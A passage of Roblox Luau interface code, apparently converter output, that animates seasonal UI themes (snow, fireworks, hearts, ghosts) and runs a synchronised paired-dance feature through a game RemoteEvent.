			gradient.Offset = Vector2.new(math.sin(clock * 0.22) * 0.12, math.cos(clock * 0.18) * 0.07)
		end
		if rim then
			local christmas = entry.id == "natal"
			if entry.effect == "night" then
				rim.Transparency = 0.12 + math.sin(clock * 0.45) * 0.018
			elseif christmas then
				rim.Transparency = 0.14 + math.sin(clock * 0.65) * 0.025
			elseif entry.id == "ano-novo" then
				rim.Transparency = 0.20 + math.sin(clock * 2.4) * 0.08
			elseif entry.id == "galaxia" then
				rim.Transparency = 0.09 + math.sin(clock * 0.62) * 0.025
			elseif entry.id == "halloween" then
				rim.Transparency = 0.16 + math.sin(clock * 0.72) * 0.025
			else
				rim.Transparency = (christmas and 0.08 or 0.22) + math.sin(clock * 1.7) * (christmas and 0.035 or 0.08)
			end
		end
		if rimGradient then
			if entry.id == "galaxia" then
				rimGradient.Rotation = (18 + clock * 7) % 360
				rimGradient.Offset = Vector2.new(math.sin(clock * 0.12) * 0.10, math.cos(clock * 0.10) * 0.06)
				if galaxyBorderGradient then
					galaxyBorderGradient.Rotation = (212 - clock * 4.5) % 360
					galaxyBorderGradient.Offset = Vector2.new(math.sin(clock * 0.11) * 0.12, math.cos(clock * 0.08) * 0.08)
				end
				if galaxyBorderGlow then
					local glow = (math.sin(clock * 0.75) + 1) * 0.5
					galaxyBorderGlow.Transparency = 0.86 - glow * 0.08
				end
			elseif entry.id == "natal" then
				rimGradient.Rotation = 45
				rimGradient.Offset = Vector2.new(math.sin(clock * 0.2) * 0.035, 0)
			elseif entry.id == "halloween" then
				rimGradient.Rotation = (20 + clock * 5) % 360
				rimGradient.Offset = Vector2.new(math.sin(clock * 0.08) * 0.04, math.cos(clock * 0.06) * 0.03)
			elseif entry.effect == "night" then
				rimGradient.Rotation = (25 + clock * 3) % 360
				rimGradient.Offset = Vector2.new(math.sin(clock * 0.07) * 0.06, math.cos(clock * 0.06) * 0.04)
			else
				rimGradient.Rotation = (25 + clock * 18) % 360
				rimGradient.Offset = Vector2.new(math.sin(clock * 0.35) * 0.18, math.cos(clock * 0.28) * 0.12)
			end
		end
		local dimensions = effects.AbsoluteSize
		local scale = uiScale(mainFrame)
		local responsive = math.clamp(math.min(dimensions.X, dimensions.Y) / 420, 0.65, 1.35)
		local offset = effects.AbsolutePosition - mainFrame.AbsolutePosition

		for _, item in ipairs(decorations) do
			local object = item.object
			if item.kind == "line" or item.kind == "wire" then
				local ax, ay = item.a[1] * dimensions.X, item.a[2] * dimensions.Y
				local bx, by = item.b[1] * dimensions.X, item.b[2] * dimensions.Y
				local dx, dy = bx - ax, by - ay
				local visible = 1
				object.Position = UDim2.fromOffset((ax + bx) * 0.5, (ay + by) * 0.5)
				object.Size = UDim2.fromOffset(math.sqrt(dx * dx + dy * dy), item.thickness)
				object.Rotation = math.deg(math.atan2(dy, dx))
				object.BackgroundTransparency = 1 - item.opacity * visible
				object.Visible = visible > 0.01
			elseif item.kind == "node" then
				local px, py = item.x * dimensions.X, item.y * dimensions.Y
				local pulse = 0.8 + (math.sin(clock * 2 + item.phase) + 1) * 0.2
				local visible = 1
				object.Position = UDim2.fromScale(item.x, item.y)
				object.Size = UDim2.fromOffset(item.size * pulse, item.size * pulse)
				object.ImageTransparency = 1 - math.clamp(item.opacity * pulse * visible, 0, 1)
				object.Visible = visible > 0.01
			else
				local driftX = math.sin(clock * 0.16 + item.phase) * item.sway
				local driftY = math.cos(clock * 0.13 + item.phase) * item.sway
				local px, py = (item.x + driftX) * dimensions.X, (item.y + driftY) * dimensions.Y
				local pulse = 1 + math.sin(clock * 0.55 + item.phase) * 0.055
				local size = item.size * responsive * pulse
				local visible = 1
				if item.background then visible = math.max(visible, 0.22) end
				local opacity = item.opacity * (0.82 + math.sin(clock * 0.7 + item.phase) * 0.18) * visible
				object.Position = UDim2.fromScale(item.x + driftX, item.y + driftY)
				object.Size = UDim2.fromOffset(size, size)
				object.Rotation = item.phase * 30 + clock * item.spin
				object.ImageTransparency = 1 - opacity
				object.Visible = opacity > 0.005
			end
		end

		for _, particle in ipairs(particles) do
			local p = (clock / particle.duration + particle.phase) % 1
			local x = particle.x + math.sin(clock * 0.6 + particle.phase * 7) * particle.sway + (p - 0.5) * particle.drift
			local y = 1.08 - p * 1.16
			local fade = smoothstep(math.min(p * 7, (1 - p) * 7, 1))
			local rotation = math.sin(clock * 0.8 + particle.phase * 6) * (entry.effect == "hearts" and 14 or 10)
			local pulse = 1 + math.sin(clock * (entry.effect == "hearts" and 2 or 1.2) + particle.phase * 8)
				* (entry.effect == "hearts" and 0.09 or 0.04)
			local burstCenter
			if entry.effect == "snow" then
				y = p * 1.16 - 0.08
				rotation = clock * particle.spin + particle.phase * 90
				if particle.key == "dot" then rotation = 0 end
			elseif entry.effect == "ice" then
				y = p * 1.16 - 0.08
				rotation = particle.key == "dot" and 0 or particle.phase * 60 + clock * particle.spin * 0.22
				pulse = 1 + math.sin(clock * 0.42 + particle.phase * 5) * 0.025
			elseif entry.effect == "night" then
				local flicker = (math.sin(clock * 13 + particle.phase * 31) + 1) * 0.5
				x = particle.x + math.sin(clock * 3.5 + particle.phase * 19) * 0.012
				y = particle.y + math.cos(clock * 4.2 + particle.phase * 23) * 0.012
				fade = 0.18 + flicker * 0.82
				pulse = 0.72 + flicker * 0.38
				rotation = particle.phase * 360 + clock * 16
			elseif entry.effect == "ghosts" then
				x = particle.x + math.sin(clock * 0.32 + particle.phase * 5) * 0.014
				y = particle.y + math.cos(clock * 0.40 + particle.phase * 7) * 0.020
				fade = 0.62 + (math.sin(clock * 0.55 + particle.phase * 6) + 1) * 0.15
				rotation = math.sin(clock * 0.38 + particle.phase * 4) * (particle.key == "ghost" and 5 or 16)
				pulse = 1 + math.sin(clock * 0.65 + particle.phase * 8) * (particle.key == "ghost" and 0.025 or 0.08)
			elseif entry.effect == "stars" then
				y = particle.y + math.sin(clock * 0.2 + particle.phase * 6) * 0.007
				x = particle.x + math.sin(clock * 0.18 + particle.phase * 8) * 0.008
				fade = 0.18 + (math.sin(clock * (particle.key == "dot" and 2.4 or 1.5) + particle.phase * 12) + 1) * 0.41
				rotation = particle.phase * 90 + clock * particle.spin * 0.12
				pulse = 0.72 + fade * 0.58
			elseif entry.effect == "fireworks" then
				local burst = (clock / 4.6 + particle.group * 0.19) % 1
				local cycle = math.floor(clock / 4.6 + particle.group * 0.19)
				local group = bursts[particle.group]
				if not group or group.cycle ~= cycle then
					local cx, cy = openPoint(14)
					group = {x = cx, y = cy, cycle = cycle}
					bursts[particle.group] = group
				end
				burstCenter = group
				local radius = (1 - (1 - burst) ^ 3) * math.min(dimensions.X, dimensions.Y) * 0.34
				x = group.x + math.cos(particle.angle) * radius / math.max(dimensions.X, 1)
				y = group.y + (math.sin(particle.angle) * radius + burst * burst * math.min(dimensions.X, dimensions.Y) * 0.16) / math.max(dimensions.Y, 1)
				fade = smoothstep(math.min(burst * 18, 1)) * (1 - burst) ^ 1.65
				pulse = 1.35 - burst * 0.72
			end
			local px, py = x * dimensions.X, y * dimensions.Y
			local object = particle.object
			object.Position = UDim2.fromScale(x, y)
			object.Rotation = rotation
			object.Size = UDim2.fromOffset(particle.size * pulse, particle.size * pulse)
			local edge = smoothstep(math.min(px, py, dimensions.X - px, dimensions.Y - py) / math.max(10, object.AbsoluteSize.X))
			local opacity = fade * particle.opacity * edge
			object.Visible = opacity > 0.005
			if object.Visible then
				if particle.customParts then
					for _, part in ipairs(particle.customParts) do
						part.BackgroundTransparency = 1 - opacity
					end
				else
					object.ImageTransparency = 1 - opacity
				end
				if particle.ghostFaceParts then
					for _, part in ipairs(particle.ghostFaceParts) do
						part.BackgroundTransparency = 1 - opacity * 0.96
					end
				end
				if particle.glow then
					particle.glow.ImageTransparency = 1 - opacity * (entry.effect == "stars" and 0.42 or 0.28)
				end
				if particle.trail and burstCenter then
					local cx, cy = burstCenter.x * dimensions.X, burstCenter.y * dimensions.Y
					local dx, dy = px - cx, py - cy
					particle.trail.Position = UDim2.fromOffset((cx + px) * 0.5 / scale, (cy + py) * 0.5 / scale)
					particle.trail.Size = UDim2.fromOffset(math.max(4, math.sqrt(dx * dx + dy * dy) / scale), particle.key == "sparkle" and 2.5 or 1.5)
					particle.trail.Rotation = math.deg(math.atan2(dy, dx))
					particle.trail.BackgroundTransparency = 1 - opacity * 0.72
					particle.trail.Visible = opacity > 0.01
				end
			elseif particle.glow then
				particle.glow.ImageTransparency = 1
			end
			if particle.trail and not object.Visible then
				particle.trail.Visible = false
			end
		end
		for index, bulb in ipairs(bulbs) do
			local wave = (math.sin(clock * 1.35 + bulb.phase) + 1) * 0.5
			local chase = math.max(0, math.cos(clock * 0.82 - index * 0.58))
			local energy = math.clamp(0.18 + wave * 0.30 + chase * 0.32, 0, 0.82)
			bulb.lamp.ImageTransparency = 1 - (0.56 + energy * 0.36)
			bulb.lamp.Size = UDim2.fromOffset(7.5 + energy * 0.7, 9.5 + energy * 0.8)
			bulb.glow.ImageTransparency = 1 - (0.03 + energy * 0.22)
			bulb.glow.Size = UDim2.fromOffset(16 + energy * 8, 16 + energy * 8)
			bulb.highlight.ImageTransparency = 1 - energy * 0.68
		end
	end

	updateRenderer = function()
		if not alive then return end
		local logoAnimated = motion and logoGradient and logoGradient.Enabled
		local shouldRun = panelVisible() and (transition ~= nil or (motion and (catalog[current].effect ~= nil or logoAnimated)))
		if shouldRun and not renderer then
			renderer = RunService.RenderStepped:Connect(animate)
		elseif not shouldRun and renderer then
			renderer:Disconnect()
			renderer = nil
		end
	end

	local function updateSelection()
		activeLabel.Text = "Selecionado: " .. catalog[current].name
		toggleLabel.Text = motion and "Ligados" or "Desligados"
		toggleLabel.TextColor3 = motion and rgb(131, 235, 185) or rgb(161, 172, 196)
		for id, item in pairs(buttons) do
			local selected = id == current
			item.badge.Visible = selected
			item.border.Color = selected and rgb(223, 235, 255) or rgb(86, 107, 148)
			item.border.Thickness = selected and 2 or 1
			item.border.Transparency = selected and 0 or 0.55
		end
	end

	applyTheme = function(id)
		if not alive or not catalog[id] then return false end
		local entry = catalog[id]
		-- Clicar no tema ja equipado nao deve reconstruir efeitos nem reiniciar a transicao.
		if current == id then
			updateSelection()
			updateRenderer()
			return true
		end
		current = id
		saveTheme(id)
		temas:SetAttribute("CurrentTheme", entry.name)
		setLogoTheme(entry)
		for object in pairs(originalGradients) do if object.Parent then object.Enabled = false end end
		gradient.Rotation = entry.id == "namorados" and 0 or (entry.effect and 28 or 0)
		gradient.Offset = Vector2.zero
		gradient.Enabled = true
		gradient.Color = ColorSequence.new(liveA, liveB)
		mainFrame.BackgroundColor3 = white
		transition = {a = liveA, b = liveB, target = entry, elapsed = 0}
		buildEffects(entry)
		updateSelection()
		if not panelVisible() then
			liveA, liveB = entry.a, entry.b
			gradient.Color = ColorSequence.new(liveA, liveB)
			transition = nil
			if id == "namorados" then gradient.Color = romanceGradient(0) end
			if id == "original" then
				restore()
			elseif not entry.effect then
				gradient.Enabled = false
				mainFrame.BackgroundColor3 = entry.a
			end
		end
		updateRenderer()
		return true
	end

	local function setMotion(enabled)
		motion = enabled == true
		if current == "namorados" then
			gradient.Color = romanceGradient()
			gradient.Rotation = 0
			gradient.Offset = Vector2.zero
		end
		mainFrame:SetAttribute("HPXThemeMotion", motion)
		gradient.Offset = Vector2.zero
		gradient.Rotation = catalog[current].effect and 28 or 0
		buildEffects(catalog[current])
		setLogoTheme(catalog[current])
		updateSelection()
		updateRenderer()
	end

	local function shutdown()
		if not alive then return end
		alive = false
		if renderer then
			renderer:Disconnect()
			renderer = nil
		end
		for _, connection in ipairs(connections) do connection:Disconnect() end
		clearEffects()
		if mainFrame.Parent then restore() end
		for _, object in ipairs(owned) do object:Destroy() end
		table.clear(connections)
	end

	controller.OnInvoke = function(action, value)
		if action == "Shutdown" then shutdown()
		elseif action == "Apply" then return applyTheme(value)
		elseif action == "Motion" then setMotion(value)
		elseif action == "State" then return {theme = current, motion = motion, particles = #particles} end
		return nil
	end

	connect(reset.Activated, function() applyTheme("original") end)
	connect(motionButton.Activated, function() setMotion(not motion) end)
	connect(mainFrame.Destroying, shutdown)
	connect(root.Destroying, shutdown)
	if script and typeof(script) == "Instance" then connect(script.Destroying, shutdown) end
	local node = mainFrame
	while node do
		if node:IsA("GuiObject") then connect(node:GetPropertyChangedSignal("Visible"), updateRenderer)
		elseif node:IsA("LayerCollector") then connect(node:GetPropertyChangedSignal("Enabled"), updateRenderer) end
		node = node.Parent
	end
	connect(mainFrame:GetPropertyChangedSignal("AbsoluteSize"), updateRenderer)
	resize()
	local initial = loadSavedTheme()
	if not initial or not catalog[initial] then
		initial = mainFrame:GetAttribute("HPXThemeId")
	end
	if initial and catalog[initial] then
		applyTheme(initial)
	else
		updateSelection()
	end

	for _, asset in pairs(ASSETS) do task.spawn(loadAsset, asset) end

	return controller



end
local function XSSVWO_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Dance.DancasHPX
    local script = Instance.new("LocalScript")
    script.Name = "DancasHPX"
    script.Parent = Converted["_Dance"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local player = game:GetService("Players").LocalPlayer
	local remote = game:GetService("ReplicatedStorage"):WaitForChild("HPX_Dance")
	local list = script.Parent.ScrollingFrame
	local dances = {}
	local button
	local session, current, moveConnection, stopConnection
	local cache = {}
	local roles = {"RequesterAnimationId", "PartnerAnimationId"}

	-- Ao replicar pela primeira vez, a faixa remota pode começar atrasada.
	-- Corrija a fase localmente, inclusive para quem chegou durante a dança.
	local collection = game:GetService("CollectionService")
	local tag = "HPX_DanceDancer"
	local function sync(hum)
		while hum.Parent and hum:HasTag(tag) do
			local startTime = hum:GetAttribute("HPX_DanceStart")
			local asset = hum:GetAttribute("HPX_DanceAsset")
			if not startTime or not asset then task.wait(0.1) continue end
			local animator = hum:FindFirstChildOfClass("Animator")
			local elapsed = workspace:GetServerTimeNow() - startTime
			if animator and elapsed >= 0 then
				for _, track in animator:GetPlayingAnimationTracks() do
					if track.Animation and track.Animation.AnimationId == asset and track.IsPlaying and track.Length > 0 then
						local phase = elapsed % track.Length
						local delta = math.abs(track.TimePosition - phase)
						if math.min(delta, track.Length - delta) > 0.06 then
							track.TimePosition = phase
						end
					end
				end
			end
			task.wait(0.2)
		end
	end
	collection:GetInstanceAddedSignal(tag):Connect(sync)
	for _, hum in collection:GetTagged(tag) do task.spawn(sync, hum) end

	local function display(label, color)
		button.Titulo.Text = label
		button.BackgroundColor3 = color or dances[button.Name].idleColor
	end

	local function stop(message)
		session = nil
		if moveConnection then moveConnection:Disconnect() moveConnection = nil end
		if stopConnection then stopConnection:Disconnect() stopConnection = nil end
		if current then current:Stop(0.12) current = nil end
		if not button then return end
		local oldButton = button
		button = nil
		oldButton.Titulo.Text = message or oldButton.Name
		oldButton.BackgroundColor3 = dances[oldButton.Name].idleColor
		if message then
			task.delay(2, function()
				if oldButton ~= button and oldButton.Titulo.Text == message then oldButton.Titulo.Text = oldButton.Name end
			end)
		end
	end

	local function hideOwnPrompt(obj)
		if obj.Name == "HPX_DancePrompt" and obj:IsA("ProximityPrompt") then
			obj.Enabled = false
		end
	end
	local function watch(char)
		char.DescendantAdded:Connect(hideOwnPrompt)
		for _, obj in char:GetDescendants() do hideOwnPrompt(obj) end
	end
	player.CharacterAdded:Connect(watch)
	if player.Character then watch(player.Character) end
	player.CharacterRemoving:Connect(function()
		stop()
		for _, track in cache do track:Destroy() end
		table.clear(cache)
	end)

	local function prepare(id, index)
		local animations = dances[button.Name].animations
		local key = animations[index].AnimationId
		-- Pré-carregar o par evita atraso na primeira reprodução do parceiro.
		pcall(function() game:GetService("ContentProvider"):PreloadAsync(animations) end)
		if session ~= id then return end
		local char = player.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		local animator = hum and hum:FindFirstChildOfClass("Animator")
		if not animator then return remote:FireServer("Failed", id) end
		local track = cache[key]
		if not track then
			local anim = animations[index]
			local ok, result = pcall(animator.LoadAnimation, animator, anim)
			if not ok then
				warn("[HPX Dance]", result)
				return remote:FireServer("Failed", id)
			end
			track = result
			cache[key] = track
			track.Looped = true
			track.Priority = Enum.AnimationPriority.Action3
		end
		local deadline = os.clock() + 10
		while session == id and track.Length == 0 and os.clock() < deadline do task.wait(0.05) end
		if session ~= id then return end
		if track.Length == 0 then
			cache[key] = nil
			track:Destroy()
			return remote:FireServer("Failed", id)
		end
		current = track
		remote:FireServer("Ready", id)
	end

	local function play(id, at)
		local hum = player.Character and player.Character:FindFirstChildOfClass("Humanoid")
		if not hum or not current then return remote:FireServer("Failed", id) end
		local delayTime = at - workspace:GetServerTimeNow()
		if delayTime > 0 then task.wait(delayTime) end
		if session ~= id then return end
		display("Parar " .. button.Name, Color3.fromRGB(24,130,83))
		current:Play(0.1)
		current.TimePosition = math.max(0, workspace:GetServerTimeNow() - at) % current.Length
		stopConnection = current.Stopped:Once(function() remote:FireServer("Cancel", id) end)
		moveConnection = hum:GetPropertyChangedSignal("MoveDirection"):Connect(function()
			if hum.MoveDirection.Magnitude > 0.1 then
				moveConnection:Disconnect()
				remote:FireServer("Cancel", id)
			end
		end)
	end

	for _, cmd in list:GetChildren() do
		if cmd:GetAttribute("DanceType") ~= "PairedProximity" then continue end
		local animations = {}
		for i, role in roles do
			local anim = Instance.new("Animation")
			anim.AnimationId = cmd:GetAttribute(role)
			animations[i] = anim
		end
		dances[cmd.Name] = {button = cmd, idleColor = cmd.BackgroundColor3, animations = animations}
		cmd.Executar.Event:Connect(function(down)
			if down == false then return end
			if not session then
				remote:FireServer("Invite", cmd.Name)
			elseif cmd == button then
				remote:FireServer("Cancel", session)
			end
		end)
	end

	remote.OnClientEvent:Connect(function(action, id, value, name)
		if name and dances[name] then button = dances[name].button end
		if action == "Invite" then
			session = id
			display("Aguardando...", Color3.fromRGB(40,95,153))
		elseif action == "Prepare" then
			session = id
			display("Carregando...", Color3.fromRGB(40,95,153))
			prepare(id, value)
		elseif action == "Error" and not session then
			stop(value)
		elseif session == id then
			if action == "Play" then play(id, value)
			elseif action == "Stop" then stop(value) end
		end
	end)
end

coroutine.wrap(QNBH_fake_script)()
coroutine.wrap(DRPBE_fake_script)()
coroutine.wrap(WIQEUF_fake_script)()
coroutine.wrap(VOFSNTV_fake_script)()
coroutine.wrap(VMGJEF_fake_script)()
coroutine.wrap(YODQBM_fake_script)()
coroutine.wrap(UJVYA_fake_script)()
coroutine.wrap(VMKWJ_fake_script)()
coroutine.wrap(GVTA_fake_script)()
coroutine.wrap(HTYIU_fake_script)()
coroutine.wrap(BAWLOL_fake_script)()
coroutine.wrap(XEEDT_fake_script)()
coroutine.wrap(VGKX_fake_script)()
coroutine.wrap(ZIDNXU_fake_script)()
coroutine.wrap(FQHIB_fake_script)()
coroutine.wrap(UHABB_fake_script)()
coroutine.wrap(XFDAV_fake_script)()
coroutine.wrap(QNQMCGI_fake_script)()
coroutine.wrap(HYYJTJ_fake_script)()
coroutine.wrap(KUSMO_fake_script)()
coroutine.wrap(JHRDG_fake_script)()
coroutine.wrap(SATMDJU_fake_script)()
coroutine.wrap(PCZZ_fake_script)()
coroutine.wrap(CEOJGRJ_fake_script)()
coroutine.wrap(ISVOM_fake_script)()
coroutine.wrap(TZHIPP_fake_script)()
coroutine.wrap(JPYFEI_fake_script)()
coroutine.wrap(XYDMSUK_fake_script)()
coroutine.wrap(ALVYRU_fake_script)()
coroutine.wrap(IFSY_fake_script)()
coroutine.wrap(TIABW_fake_script)()
coroutine.wrap(XSYPHZW_fake_script)()
coroutine.wrap(IMMNFY_fake_script)()
coroutine.wrap(LUUDHTA_fake_script)()
coroutine.wrap(XSSVWO_fake_script)()-- Please leave these comments in and leave credit, it took me a while to make this